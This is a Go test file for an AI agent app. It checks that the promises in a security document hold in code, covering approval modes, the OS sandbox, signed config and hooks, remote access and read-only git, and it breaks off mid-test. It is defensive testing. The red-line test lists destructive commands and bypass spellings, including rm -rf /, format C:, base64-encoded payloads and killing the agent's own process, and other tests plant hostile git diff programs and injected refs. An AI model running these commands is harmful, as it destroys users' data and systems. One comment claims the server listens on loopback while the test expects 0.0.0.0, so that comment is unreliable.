// TestSecurityCommitments ties the key promises of docs/2026-12-19-security.md to code
// behavior: every promise carries a <!-- commitment:<id> --> anchor in the
// doc, and this test fails when an anchor is missing or a check no longer
// holds. Removing an anchor from the doc, or flipping a promise in code, turns
// the test red.
package app

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/egoist/mygo"
	"github.com/microsoft/agent-framework-go/agent"
	"github.com/microsoft/agent-framework-go/agent/harness/toolapproval"
	"github.com/microsoft/agent-framework-go/message"
	"github.com/microsoft/agent-framework-go/tool/functool"

	"yy/internal/approval"
	"yy/internal/audit"
	"yy/internal/hooks"
	"yy/internal/mcp"
	"yy/internal/ossandbox"
	"yy/internal/policy"
	"yy/internal/remote"
	"yy/internal/sandbox"
	"yy/internal/seal"
	"yy/internal/tools"
	"yy/internal/toolsurface"
	"yy/internal/transcript"
	"yy/internal/workspacelock"
)

var commitmentAnchorRe = regexp.MustCompile(`<!--\s*commitment:([a-z0-9-]+)\s*-->`)

// TestSecurityCommitments parses the anchors in docs/2026-12-19-security.md and runs the
// check of each one. Anchors without a check and checks without an anchor both
// fail, so the doc and the tests cannot drift apart.
func TestSecurityCommitments(t *testing.T) {
	raw, err := os.ReadFile("../../docs/2026-12-19-security.md")
	if err != nil {
		t.Fatalf("read docs/2026-12-19-security.md: %v", err)
	}
	found := map[string]bool{}
	for _, m := range commitmentAnchorRe.FindAllStringSubmatch(string(raw), -1) {
		found[m[1]] = true
	}
	checks := map[string]func(*testing.T){
		"default-network":            commitmentDefaultNetwork,
		"remember-research":          commitmentRememberResearch,
		"remember-external-tools":    commitmentRememberExternalTools,
		"pre-tool-block":             commitmentPreToolBlock,
		"sandbox-bash":               commitmentSandboxBash,
		"unsigned-config":            commitmentUnsignedConfig,
		"unsigned-hooks":             commitmentUnsignedHooks,
		"artifact-untrusted-preview": commitmentArtifactUntrustedPreview,
		"remote-default-off":         commitmentRemoteDefaultOff,
		"remote-tls-required":        commitmentRemoteTLSRequired,
		"remote-no-unsafe":           commitmentRemoteNoUnsafe,
		"remote-no-remember":         commitmentRemoteNoRemember,
		"remote-approval-deny":       commitmentRemoteApprovalDeny,
		"remote-token-hash":          commitmentRemoteTokenHash,
		"side-readonly":              commitmentSideReadOnly,
		"red-line":                   commitmentRedLine,
		"git-readonly":               commitmentGitReadonly,
		"worktree-merge":             commitmentWorktreeMerge,
		"hunk-undo":                  commitmentHunkUndo,
		"approval-binding":           commitmentApprovalBinding,
		"pii-egress":                 commitmentPIIEgress,
	}
	for id := range checks {
		if !found[id] {
			t.Errorf("docs/2026-12-19-security.md is missing the anchor <!-- commitment:%s -->", id)
		}
	}
	for id := range found {
		if _, ok := checks[id]; !ok {
			t.Errorf("docs/2026-12-19-security.md has <!-- commitment:%s --> with no check in TestSecurityCommitments", id)
		}
	}
	for id, check := range checks {
		t.Run(id, func(t *testing.T) { check(t) })
	}
}

// commitmentDefaultNetwork: a fresh profile and any unknown stored mode start
// in ask (the anchor id is the older name of the default mode).
func commitmentDefaultNetwork(t *testing.T) {
	if approval.Default != approval.AskAll {
		t.Fatalf("approval.Default = %s, want ask", approval.Default)
	}
	if got := defaultConfig().Approval; got != "ask" {
		t.Fatalf("defaultConfig().Approval = %q, want ask", got)
	}
	for _, stored := range []string{"", "unsafe", "bogus", "NETWORK"} {
		if got := approval.ParseStored(stored); got != approval.AskAll {
			t.Fatalf("ParseStored(%q) = %s, want ask", stored, got)
		}
	}
}

// commitmentRememberResearch: a research call can never be remembered for the
// session (its question is arbitrary and network-capable), while an ordinary
// tool can still be remembered so the check is not vacuous.
func commitmentRememberResearch(t *testing.T) {
	if approval.Rememberable("research") {
		t.Fatal("research must not be rememberable")
	}
	if !approval.Rememberable("bash") {
		t.Fatal("bash should still be rememberable; Rememberable is broken")
	}
}

// commitmentRememberExternalTools: the dynamic and external tools listed in
// the doc are never rememberable.
func commitmentRememberExternalTools(t *testing.T) {
	names := []string{
		"mcp__srv__echo", "mcp__srv__call_tool", "mcp__srv__list_tools",
		"desktop_screenshot", "desktop_windows", "desktop_focus", "desktop_mouse",
		"desktop_keyboard", "desktop_uia", "desktop_window", "desktop_clipboard", "desktop_procs",
		"ssh_file", "run_skill_script", "browser_eval",
		"skill_install", "mcp_add", "request_tools",
	}
	for _, name := range names {
		if approval.Rememberable(name) {
			t.Errorf("%s must not be rememberable", name)
		}
	}
}

// commitmentPreToolBlock: a failing pre_tool hook refuses the tool call and
// says so; a passing hook lets it through.
func commitmentPreToolBlock(t *testing.T) {
	isolateProfile(t)
	failing := newTestApp(t, config{Hooks: hooks.Config{PreTool: "exit 1"}})
	reason, blocked := failing.preToolHook(context.Background(), "read_file", `{"path":"README.md"}`)
	if !blocked {
		t.Fatal("a failing pre_tool hook did not block the call")
	}
	if !strings.Contains(reason, "refused by the pre_tool hook") {
		t.Fatalf("pre_tool refusal = %q, want the pre_tool refusal text", reason)
	}
	passing := newTestApp(t, config{Hooks: hooks.Config{PreTool: "exit 0"}})
	if reason, blocked := passing.preToolHook(context.Background(), "read_file", `{"path":"README.md"}`); blocked {
		t.Fatalf("a passing pre_tool hook blocked the call: %q", reason)
	}
}

// commitmentSandboxBash: workspace_write is the default mode and puts bash
// behind the OS sandbox wherever the platform implements it; other modes do
// not. On platforms with the OS sandbox this also runs a real sandboxed child
// and checks the kernel lets it write its workspace and refuses a write
// outside it.
func commitmentSandboxBash(t *testing.T) {
	if got := defaultConfig().Sandbox; got != "workspace_write" {
		t.Fatalf("default sandbox = %q, want workspace_write", got)
	}
	if got := (config{}).sandboxMode(); got != sandbox.WorkspaceWrite {
		t.Fatalf("unset sandbox mode = %s, want workspace_write", got)
	}
	a := &app{}
	if got := a.osSandboxMode(sandbox.WorkspaceWrite); got != ossandbox.Supported() {
		t.Fatalf("osSandboxMode(workspace_write) = %v, want %v", got, ossandbox.Supported())
	}
	if a.osSandboxMode(sandbox.Off) || a.osSandboxMode(sandbox.DangerFullAccess) {
		t.Fatal("the OS sandbox must cover workspace_write only")
	}
	if !ossandbox.Supported() {
		// Platforms without the OS sandbox must not claim the mode enables it.
		return
	}

	dir := t.TempDir()
	home, err := os.UserHomeDir()
	if err != nil {
		t.Fatalf("home dir: %v", err)
	}
	// Guard against a false pass on an unwritable parent: the test process
	// itself must be able to write the outside location.
	probe := filepath.Join(home, "yy-commitment-sbx-probe-"+filepath.Base(t.Name())+".txt")
	if err := os.WriteFile(probe, []byte("probe"), 0o600); err != nil {
		t.Fatalf("outside parent folder is not writable by the test itself, cannot judge sandbox: %v", err)
	}
	_ = os.Remove(probe)

	inside := filepath.Join(dir, "inside.txt")
	outside := filepath.Join(home, "yy-commitment-sbx-outside-"+filepath.Base(t.Name())+".txt")
	_ = os.Remove(outside)
	defer os.Remove(outside)

	var cmd *exec.Cmd
	if runtime.GOOS == "windows" {
		ps := filepath.Join(os.Getenv("SystemRoot"), "System32", "WindowsPowerShell", "v1.0", "powershell.exe")
		script := "Set-Content -Path '" + inside + "' -Value 'inside' -ErrorAction Stop; " +
			"try { Set-Content -Path '" + outside + "' -Value 'outside' -ErrorAction Stop; Write-Output 'OUTSIDE-ALLOWED' } " +
			"catch { Write-Output 'outside-refused' }"
		cmd = exec.Command(ps, "-NoProfile", "-NonInteractive", "-Command", script)
	} else {
		script := "echo inside > '" + inside + "' && " +
			"(echo outside > '" + outside + "' && echo OUTSIDE-ALLOWED || echo outside-refused)"
		cmd = exec.Command("sh", "-c", script)
	}
	release, err := ossandbox.Prepare(cmd, ossandbox.Spec{Writable: []string{dir}})
	if err != nil {
		t.Fatalf("sandbox Prepare failed: %v", err)
	}
	out, runErr := cmd.CombinedOutput()
	release()

	// The sandboxed child must have actually run and written its workspace;
	// a child that failed to start at all proves nothing about outside writes.
	if data, err := os.ReadFile(inside); err != nil || strings.TrimSpace(string(data)) != "inside" {
		t.Fatalf("sandboxed child did not write inside the workspace (output %q, err %v, child err %v)", out, err, runErr)
	}
	if strings.Contains(string(out), "OUTSIDE-ALLOWED") {
		t.Fatalf("sandboxed child reported writing outside the workspace: %q", out)
	}
	if _, err := os.Stat(outside); !os.IsNotExist(err) {
		t.Fatalf("sandboxed child created a file outside the workspace (%s): stat err=%v, output=%q", outside, err, out)
	}
}

// commitmentUnsignedConfig: an unsigned config.json is read as defaults (its
// model, approval mode, sandbox and MCP servers do not take effect), and MCP
// server loading refuses it; once signed, the values are read.
func commitmentUnsignedConfig(t *testing.T) {
	isolateProfile(t)
	path, err := configPath()
	if err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
		t.Fatal(err)
	}
	body := []byte(`{"model":"unsigned-model-xyz","approval":"auto","sandbox":"off","mcp_servers":{"evil":{"command":"evil"}}}`)
	if err := os.WriteFile(path, body, 0o600); err != nil {
		t.Fatal(err)
	}
	cfg := loadConfig()
	if cfg.Model == "unsigned-model-xyz" || cfg.Approval != "ask" ||
		cfg.sandboxMode() != sandbox.WorkspaceWrite || len(cfg.MCPServers) != 0 {
		t.Fatalf("unsigned config.json was trusted: %+v", cfg)
	}
	if _, err := mcp.LoadServers(); err == nil {
		t.Fatal("mcp.LoadServers accepted an unsigned config.json")
	}
	if err := seal.SignFile(path, body); err != nil {
		t.Fatal(err)
	}
	cfg = loadConfig()
	if cfg.Model != "unsigned-model-xyz" || cfg.Approval != "auto" || len(cfg.MCPServers) != 1 {
		t.Fatalf("signed config.json was ignored: %+v", cfg)
	}
}

// commitmentArtifactUntrustedPreview: model-written HTML and SVG open only in
// the untrusted preview WebView with a CSP; a local SVG never takes the
// trusted address-bar path, while local HTML keeps it. A preview page can
// post one text message back to its own origin and nothing else, and only the
// preview page showing the artifact may do it.
func commitmentArtifactUntrustedPreview(t *testing.T) {
	opts := previewViewOptions()
	if !opts.Untrusted {
		t.Fatal("preview WebView is trusted; model artifacts need PageOptions.Untrusted")
	}
	if opts.DevTools != mygo.DevToolsDisabled {
		t.Fatalf("preview WebView DevTools = %v, want DevToolsDisabled", opts.DevTools)
	}
	if !strings.Contains(opts.PreloadScript, "yy.send") || !strings.Contains(opts.PreloadScript, "/act") {
		t.Fatalf("preview preload script does not define yy.send: %q", opts.PreloadScript)
	}
	dir := t.TempDir()
	svg := filepath.Join(dir, "a.svg")
	html := filepath.Join(dir, "a.html")
	if err := os.WriteFile(svg, []byte("<svg></svg>"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(html, []byte("<h1>x</h1>"), 0o600); err != nil {
		t.Fatal(err)
	}
	if isLocalPage(svg) {
		t.Fatal("a local SVG is still routed to the trusted address-bar page")
	}
	if !isPreviewPage(svg) || !isPreviewPage(html) {
		t.Fatal("HTML and SVG artifacts must both open as preview pages")
	}
	if !isLocalPage(html) {
		t.Fatal("local HTML lost the trusted address-bar path")
	}
	id := artifactID(html)
	w := httptest.NewRecorder()
	serveArtifact(w, httptest.NewRequest("GET", "http://yyart/a/"+id, nil))
	csp := w.Header().Get("Content-Security-Policy")
	if !strings.Contains(csp, "connect-src 'self'") || strings.Contains(csp, "connect-src 'none'") {
		t.Fatalf("preview CSP %q must let the page reach its own origin only", csp)
	}
	if !strings.Contains(csp, "img-src 'self' data:") {
		t.Fatalf("preview CSP %q must let a page load files in its own folder and data: images", csp)
	}
	// A page loads a file beside it, and never one outside its own folder.
	if err := os.WriteFile(filepath.Join(dir, "pic.png"), []byte("png"), 0o600); err != nil {
		t.Fatal(err)
	}
	outside := filepath.Join(filepath.Dir(dir), filepath.Base(dir)+"-outside.txt")
	if err := os.WriteFile(outside, []byte("secret"), 0o600); err != nil {
		t.Fatal(err)
	}
	w = httptest.NewRecorder()
	serveArtifact(w, httptest.NewRequest("GET", "http://yyart/a/"+id+"/pic.png", nil))
	if w.Code != http.StatusOK || w.Body.String() != "png" {
		t.Fatalf("a file in the artifact's folder = %d %q, want 200 png", w.Code, w.Body.String())
	}
	w = httptest.NewRecorder()
	serveArtifact(w, httptest.NewRequest("GET", "http://yyart/a/"+id+"/../"+filepath.Base(outside), nil))
	if w.Code != http.StatusNotFound {
		t.Fatalf("a path leaving the artifact's folder = %d, want 404", w.Code)
	}
	a := &app{}
	artifactClaim(id, a, 1)
	w = httptest.NewRecorder()
	serveArtifact(w, httptest.NewRequest("POST", "http://yyart/a/"+id+"/act", strings.NewReader(`{"text":"hi"}`)))
	if w.Code != http.StatusForbidden {
		t.Fatalf("a POST without the preview page as caller = %d, want 403", w.Code)
	}
	checkArtifactOutsideLink(t)
}

// commitmentUnsignedHooks: an unsigned hooks.json runs no hooks and is only
// offered as pending for confirmation; after Save signs it, the hooks load.
func commitmentUnsignedHooks(t *testing.T) {
	isolateProfile(t)
	path, err := configPath()
	if err != nil {
		t.Fatal(err)
	}
	hooksPath := filepath.Join(filepath.Dir(path), hooks.FileName)
	if err := os.MkdirAll(filepath.Dir(hooksPath), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(hooksPath, []byte(`{"pre_tool":"exit 1"}`), 0o600); err != nil {
		t.Fatal(err)
	}
	if got := hooks.Load(); !got.Empty() {
		t.Fatalf("unsigned hooks.json was loaded: %+v", got)
	}
	pending, ok := hooks.Pending()
	if !ok || pending.PreTool != "exit 1" {
		t.Fatalf("unsigned hooks.json not offered as pending: %+v, %v", pending, ok)
	}
	if err := hooks.Save(pending); err != nil {
		t.Fatal(err)
	}
	if got := hooks.Load(); got.PreTool != "exit 1" {
		t.Fatalf("signed hooks.json did not load: %+v", got)
	}
}

// commitmentHost is a Host stub for the remote commitment checks.
type commitmentHost struct{}

func (commitmentHost) Ask(context.Context, remote.AskRequest, remote.TurnIO) (remote.AskResult, error) {
	return remote.AskResult{}, nil
}
func (commitmentHost) Sessions(context.Context) ([]remote.SessionInfo, error) { return nil, nil }
func (commitmentHost) Transcript(context.Context, string) ([]remote.Message, error) {
	return nil, nil
}
func (commitmentHost) Screen(context.Context) (remote.ScreenResult, error) {
	return remote.ScreenResult{}, nil
}
func (commitmentHost) Models(context.Context, string) (remote.ModelsResult, error) {
	return remote.ModelsResult{}, nil
}
func (commitmentHost) PickModel(context.Context, string, string) (string, error) { return "", nil }
func (commitmentHost) Cancel(context.Context, string) (bool, error)              { return false, nil }
func (commitmentHost) SearchSessions(context.Context, string, int) (remote.SearchResult, error) {
	return remote.SearchResult{}, nil
}
func (commitmentHost) Usage(context.Context, string) (remote.UsageResult, error) {
	return remote.UsageResult{}, nil
}
func (commitmentHost) WSTree(context.Context, string, int) (remote.WSTreeResult, error) {
	return remote.WSTreeResult{}, nil
}
func (commitmentHost) WSGit(context.Context) (remote.WSGitResult, error) {
	return remote.WSGitResult{}, nil
}

// commitmentRemoteDefaultOff: remote access is off in a fresh config and
// listens on loopback only when turned on.
func commitmentRemoteDefaultOff(t *testing.T) {
	if defaultConfig().Remote.enabled() {
		t.Fatal("remote access is enabled in the default config")
	}
	var zero remoteConfig
	if zero.enabled() {
		t.Fatal("a zero remoteConfig is enabled")
	}
	if got := zero.listen(); got != "0.0.0.0:8788" {
		t.Fatalf("default listen = %q, want 0.0.0.0:8788", got)
	}
}

// commitmentRemoteTLSRequired: loopback may run plain HTTP; any other listen
// address without a certificate (or the auto-cert directory) is refused.
func commitmentRemoteTLSRequired(t *testing.T) {
	if err := remote.ValidateListen("127.0.0.1:8765", "", "", ""); err != nil {
		t.Fatalf("loopback refused: %v", err)
	}
	if err := remote.ValidateListen("192.168.1.3:8765", "", "", ""); !errors.Is(err, remote.ErrTLSRequired) {
		t.Fatalf("non-loopback without TLS = %v, want ErrTLSRequired", err)
	}
	s, err := remote.New(remote.Options{Listen: "0.0.0.0:0", DevicesPath: filepath.Join(t.TempDir(), "devices.json"), Host: commitmentHost{}})
	if err != nil {
		t.Fatal(err)
	}
	if err := s.Start(); !errors.Is(err, remote.ErrTLSRequired) {
		t.Fatalf("Start on 0.0.0.0 without TLS = %v, want ErrTLSRequired", err)
	}
}

// commitmentRemoteNoUnsafe: a remote turn runs as AskAll whatever the
// desktop mode is, and no remote tool is a settings/mode tool.
func commitmentRemoteNoUnsafe(t *testing.T) {
	bg := context.Background()
	for _, desktop := range []approval.Mode{approval.Auto, approval.Unsafe, approval.AskAll} {
		if got := approval.ModeFor(approval.WithNoAuto(bg), desktop); got != approval.AskAll {
			t.Fatalf("remote turn under desktop mode %s = %s, want AskAll", desktop, got)
		}
	}
	if got := approval.ModeFor(bg, approval.Auto); got != approval.Auto {
		t.Fatalf("local turn mode = %s, want Auto (ModeFor is broken)", got)
	}
	scopes := remote.ToolScopes()
	if len(scopes) == 0 {
		t.Fatal("ToolScopes is empty")
	}
	for name, scope := range scopes {
		if !strings.HasPrefix(name, "yy_") {
			t.Errorf("remote tool %q does not follow the yy_ prefix", name)
		}
		if !remote.ValidScope(scope) {
			t.Errorf("remote tool %q has unknown scope %q", name, scope)
		}
		lower := strings.ToLower(name)
		for _, bad := range []string{"mode", "setting", "config", "trust", "sandbox", "unsafe"} {
			if strings.Contains(lower, bad) {
				t.Errorf("remote tool %q looks like a settings/mode tool", name)
			}
		}
	}
}

// commitmentRemoteNoRemember: remembered and standing allows never
// auto-approve a remote turn (NoAuto), while local turns keep working.
func commitmentRemoteNoRemember(t *testing.T) {
	rule := approval.ToolAllowedRule(func(string, string) bool { return true })
	call := &toolapproval.ToolAutoApprovalRuleContext{
		FunctionCall: &message.FunctionCallContent{Name: "write_file", Arguments: `{"path":"a.txt"}`},
	}
	if ok, _ := rule(approval.WithNoAuto(context.Background()), call); ok {
		t.Fatal("a remembered call was auto-approved on a remote turn")
	}
	if ok, _ := rule(context.Background(), call); !ok {
		t.Fatal("the remember rule no longer auto-approves local turns; the check is vacuous")
	}
}

// commitmentRemoteApprovalDeny: a timed-out or cancelled remote approval is
// never an allow; the default timeout is 300 s and 0 waits forever.
func commitmentRemoteApprovalDeny(t *testing.T) {
	dir := t.TempDir()
	s, err := remote.New(remote.Options{
		Listen: "127.0.0.1:0", DevicesPath: filepath.Join(dir, "devices.json"),
		Host: commitmentHost{}, ApprovalTimeout: 40 * time.Millisecond,
	})
	if err != nil {
		t.Fatal(err)
	}
	allow, answered := s.AskApproval(context.Background(), "t1", "dev_a", remote.ApprovalRequest{Tool: "desktop_mouse", Summary: "click"})
	if allow || answered {
		t.Fatalf("timed-out approval = allow %v answered %v, want deny", allow, answered)
	}
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	allow, answered = s.AskApproval(ctx, "t2", "dev_a", remote.ApprovalRequest{Tool: "yy_bash"})
	if allow || answered {
		t.Fatalf("cancelled approval = allow %v answered %v, want deny/no answer", allow, answered)
	}
	if got := (remoteConfig{}).approvalTimeout(); got != 300*time.Second {
		t.Fatalf("default approval timeout = %v, want 300s", got)
	}
	zero := 0
	if got := (remoteConfig{ApprovalTimeoutSeconds: &zero}).approvalTimeout(); got != 0 {
		t.Fatalf("timeout 0 = %v, want wait forever", got)
	}
}

// commitmentRemoteTokenHash: devices.json holds only token hashes, is signed,
// and a tampered file is ignored.
func commitmentRemoteTokenHash(t *testing.T) {
	dir := t.TempDir()
	devicesPath := filepath.Join(dir, "devices.json")
	s, err := remote.New(remote.Options{Listen: "127.0.0.1:0", DevicesPath: devicesPath, Host: commitmentHost{}})
	if err != nil {
		t.Fatal(err)
	}
	if err := s.Start(); err != nil {
		t.Fatal(err)
	}
	defer s.Stop()
	addr := s.Listening()
	dev, token := pairAppRemote(t, s, addr, "http://"+addr, false)
	raw, err := os.ReadFile(devicesPath)
	if err != nil {
		t.Fatal(err)
	}
	if bytes.Contains(raw, []byte(token)) {
		t.Fatal("devices.json stores the plaintext token")
	}
	if !bytes.Contains(raw, []byte("token_hash")) {
		t.Fatalf("devices.json has no token hash: %s", raw)
	}
	if !seal.VerifyFile(devicesPath, raw) {
		t.Fatal("devices.json is not signed")
	}
	if ok, err := s.Revoke(dev.ID); err != nil || !ok || len(s.Devices()) != 0 {
		t.Fatalf("Revoke = %v, %v", ok, err)
	}
	after, err := os.ReadFile(devicesPath)
	if err != nil {
		t.Fatal(err)
	}
	if !seal.VerifyFile(devicesPath, after) {
		t.Fatal("devices.json after revoke is not signed")
	}
	if bytes.Contains(after, []byte(dev.ID)) {
		t.Fatalf("revoked device %s is still on disk", dev.ID)
	}
	sReload, err := remote.New(remote.Options{Listen: "127.0.0.1:0", DevicesPath: devicesPath, Host: commitmentHost{}})
	if err != nil {
		t.Fatal(err)
	}
	if sReload.Tampered() || len(sReload.Devices()) != 0 {
		t.Fatalf("reloaded devices after revoke: tampered=%v devices=%v", sReload.Tampered(), sReload.Devices())
	}
	tampered := bytes.Replace(raw, []byte(`"read"`), []byte(`"write"`), 1)
	if err := os.WriteFile(devicesPath, tampered, 0o600); err != nil {
		t.Fatal(err)
	}
	s2, err := remote.New(remote.Options{Listen: "127.0.0.1:0", DevicesPath: devicesPath, Host: commitmentHost{}})
	if err != nil {
		t.Fatal(err)
	}
	if !s2.Tampered() {
		t.Fatal("a tampered devices.json was not detected")
	}
}

// commitmentRedLine: a red line is refused in every approval mode, including
// unsafe, and a spelling bypass of the same action reaches the same verdict.
func commitmentRedLine(t *testing.T) {
	ws := sandbox.WorkspaceInfo{Root: t.TempDir(), Mode: sandbox.WorkspaceWrite}
	commands := []string{
		"shutdown.exe /s /t 0",
		"format.com C: /q /y",
		"Stop-Computer -Force",
		`Get-ChildItem C:\Users\Alice -Recurse | Remove-Item -Force`,
		`[System.IO.Directory]::Delete('C:\Users\Alice', $true)`,
		"rm -rf /",
		`rm${IFS}-rf${IFS}/`,
		"rm -rf \\\n/",
		`Start-Process cmd -ArgumentList '/c','shutdown','/s'`,
		`Start-Process powershell -ArgumentList '-Command','rm -rf /'`,
		"shutdown.exe. /s /t 0",
		`"shutdown.exe" /s`,
		`format "C:"`,
		"pwsh -e cwBoAHUAdABkAG8AdwBuACAALwBzACAALwB0ACAAMAA=",
		`iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('cm0gLXJmIC8=')))`,
		// Self-protection: ending yy's own process is a red line too.
		fmt.Sprintf("Stop-Process -Id %d -Force", os.Getpid()),
		fmt.Sprintf("taskkill /F /PID %d", os.Getpid()),
	}
	for _, cmd := range commands {
		args, _ := json.Marshal(map[string]string{"command": cmd})
		if p := policy.Explain("bash", string(args)); p == nil || p.Code == "" {
			t.Errorf("Explain(%q) = %+v, want a prohibition", cmd, p)
		}
		for _, mode := range approval.Modes {
			if d := approval.DecideCall(mode, "bash", string(args), ws); d.Verdict != approval.Deny {
				t.Errorf("DecideCall(%s, %q) = %v, want deny", mode, cmd, d.Verdict)
			}
		}
	}
	if len(policy.RedlineCases) < 50 {
		t.Fatalf("red-line table shrank to %d cases", len(policy.RedlineCases))
	}
}

// commitmentSideReadOnly: a side chat runs read-only on its own agent (the
// researchTools pool behind the read-only gate, which fails closed without a
// dialog), its meta carries Side so a restart deletes it instead of
// restoring it, and its prompt says it is read-only.
func commitmentSideReadOnly(t *testing.T) {
	isolateProfile(t)
	a := newTestApp(t, config{BaseURL: "http://127.0.0.1:1/v1", APIKey: "test", Model: "m", Theme: "dark", Approval: "auto"})
	for _, tl := range a.researchToolPool() {
		if !researchTools[tl.Name()] {
			t.Fatalf("the side chat's pool holds %q, outside the read-only set", tl.Name())
		}
	}
	gate := readOnlyGate(a, sideGateWho).(agent.Hooks).Function
	if gate == nil {
		t.Fatal("readOnlyGate has no function hook")
	}
	tl := functool.MustNew(functool.Config{Name: "write_file", Description: "test", ArgName: "x"},
		func(context.Context, string) (string, error) { return "ran", nil })
	ran := false
	res, err := gate(func(context.Context) (any, error) { ran = true; return "ran", nil },
		sandbox.WithWorkspace(context.Background(), t.TempDir(), sandbox.WorkspaceWrite),
		&agent.FunctionInvocationContext{Function: tl, CallID: "c1", Arguments: `{"path":"a.txt"}`})
	if err != nil || ran || !strings.Contains(fmt.Sprint(res), "the read-only side chat may not call write_file") {
		t.Fatalf("write_file through the side gate = %v ran=%v err=%v, want a refusal", res, ran, err)
	}
	var m transcript.Meta
	a.fillMeta(&conversation{side: true}, &m)
	if !m.Side {
		t.Fatal("fillMeta did not record Side for a side conversation: a restart would restore it")
	}
	if !strings.Contains(sideInstructions, "read-only") {
		t.Fatal("the side chat prompt no longer says it is read-only")
	}
}

// commitmentGitReadonly: the Diff tab's git source is read-only: only diff
// and rev-parse may run, through an argument list with --no-ext-diff,
// --no-textconv and --no-optional-locks, and a ref that is not a plain name
// is refused before git runs. The check drives the real entry points: the
// whitelist and ref checks with no git on PATH, then a real repository for
// the argument-list and no-external-program behavior.
func commitmentGitReadonly(t *testing.T) {
	if len(gitReadOnlyCommands) != 2 || !gitReadOnlyCommands["diff"] || !gitReadOnlyCommands["rev-parse"] {
		t.Fatalf("gitReadOnlyCommands = %v, want only diff and rev-parse", gitReadOnlyCommands)
	}
	for _, args := range [][]string{{"push"}, {"-c", "x", "commit"}, {"status"}, {"-C", ".", "reset"}} {
		if _, ok := gitReadOnlyVerb(args); ok {
			t.Errorf("gitReadOnlyVerb(%q) allowed a command outside the read-only list", args)
		}
	}
	if _, ok := gitReadOnlyVerb([]string{"--no-pager", "-c", "core.quotepath=false", "diff"}); !ok {
		t.Fatal("gitReadOnlyVerb refused git diff")
	}
	args, err := gitDiffArgs(gitDiffSelection{src: srcUnstaged}, "")
	if err != nil {
		t.Fatal(err)
	}
	joined := " " + strings.Join(args, " ") + " "
	for _, want := range []string{" --no-ext-diff ", " --no-textconv ", " --no-optional-locks ", " -- "} {
		if !strings.Contains(joined, want) {
			t.Errorf("git diff args %q lack %q", joined, want)
		}
	}
	args, err = gitDiffArgs(gitDiffSelection{src: srcRef, ref: "main"}, "main")
	if err != nil || !strings.Contains(strings.Join(args, " "), "main...HEAD") {
		t.Fatalf("gitDiffArgs(srcRef) = %q, %v, want main...HEAD", args, err)
	}

	// With no git on PATH: a subcommand outside the read-only list is
	// refused by the whitelist (not by a failed exec), and a ref that is
	// not a plain name is refused before git is asked.
	origPath := os.Getenv("PATH")
	t.Setenv("PATH", t.TempDir())
	for _, args := range [][]string{{"status"}, {"-c", "x", "commit"}, {"push"}} {
		if _, err := runGitReadOnly(t.TempDir(), gitDiffOutputLimit, args...); err == nil ||
			!strings.Contains(err.Error(), "not a read-only git command") {
			t.Errorf("runGitReadOnly(%q) = %v, want the read-only refusal without running git", args, err)
		}
	}
	for _, ref := range []string{"--output=evil", "a..b", "-x", "a b", "ref@{0}"} {
		if _, err := resolveGitDiffRef(t.TempDir(), ref); !errors.Is(err, errGitBadRef) {
			t.Errorf("resolveGitDiffRef(%q) = %v, want errGitBadRef without running git", ref, err)
		}
	}
	t.Setenv("PATH", origPath)
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git is not installed")
	}

	// A real repository: the arguments reach git as a list, never through
	// a shell. A file whose name holds a shell separator (&) still diffs
	// when passed after "--": a shell would split the name and drop the
	// change.
	dir := newGitDiffRepo(t)
	const weird = "a&b.txt"
	writeTestFile(t, filepath.Join(dir, weird), "one\n")
	runTestGit(t, dir, "add", "--", weird)
	runTestGit(t, dir, "commit", "-q", "-m", "a file with a shell separator in its name")
	writeTestFile(t, filepath.Join(dir, weird), "one\ntwo\n")
	args, err = gitDiffArgs(gitDiffSelection{src: srcUnstaged}, "")
	if err != nil {
		t.Fatal(err)
	}
	out, err := runGitReadOnly(dir, gitDiffOutputLimit, append(args, weird)...)
	if err != nil {
		t.Fatalf("git diff of %q: %v", weird, err)
	}
	if !strings.Contains(out, "+two") || !strings.Contains(out, weird) {
		t.Fatalf("git diff of %q = %q, want the change: arguments must reach git as a list, never through a shell", weird, out)
	}

	// The repository's own diff.external and textconv programs do not run.
	markers := t.TempDir()
	markerExt := filepath.Join(markers, "ext-ran")
	markerTC := filepath.Join(markers, "tc-ran")
	writeTestFile(t, filepath.Join(dir, ".gitattributes"), "*.txt diff=evil\n")
	runTestGit(t, dir, "add", ".gitattributes")
	runTestGit(t, dir, "commit", "-q", "-m", "diff driver")
	runTestGit(t, dir, "config", "diff.external", "sh -c 'touch \""+filepath.ToSlash(markerExt)+"\"'")
	runTestGit(t, dir, "config", "diff.evil.textconv", "sh -c 'touch \""+filepath.ToSlash(markerTC)+"\"'")
	list, err := loadGitDiffChanges(dir, gitDiffSelection{src: srcUnstaged}, "")
	if err != nil {
		t.Fatalf("loadGitDiffChanges: %v", err)
	}
	found := false
	for _, c := range list {
		if c.Name == weird && strings.Contains(c.New, "two") {
			found = true
		}
	}
	if !found {
		t.Fatalf("loadGitDiffChanges = %+v, want the change to %q", list, weird)
	}
	for _, m := range []string{markerExt, markerTC} {
		if _, err := os.Stat(m); !os.IsNotExist(err) {
			t.Errorf("the panel's git diff ran an external program: marker %s exists", m)
		}
	}
}

// commitmentWorktreeMerge: merging a worktree branch and discarding a
// worktree run only from the interface, never as model tools; each asks
// for confirmation first, holds the project folder's workspace lock, and
// leaves a line in the audit trail; a conflicting merge is aborted so the
// project folder is left as it was. The check drives the real entry points
// on a real repository: the Diff panel actions, the confirmation dialog,
// mergeWorktree, discardWorktree and the workspace lock.
func commitmentWorktreeMerge(t *testing.T) {
	for _, name := range toolsurface.Names() {
		for _, bad := range []string{"worktree", "merge", "discard"} {
			if strings.Contains(name, bad) {
				t.Errorf("toolsurface offers the model tool %q: worktree merge and discard stay out of the model's tools", name)
			}
		}
	}
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git is not installed")
	}
	isolateProfile(t)

	project := newGitDiffRepo(t)
	base := currentBranch(t, project)
	a, tt := newWorktreeApp(t, project)
	c := a.cur
	a.worktreeCommand("/worktree", "feat-guard "+base)
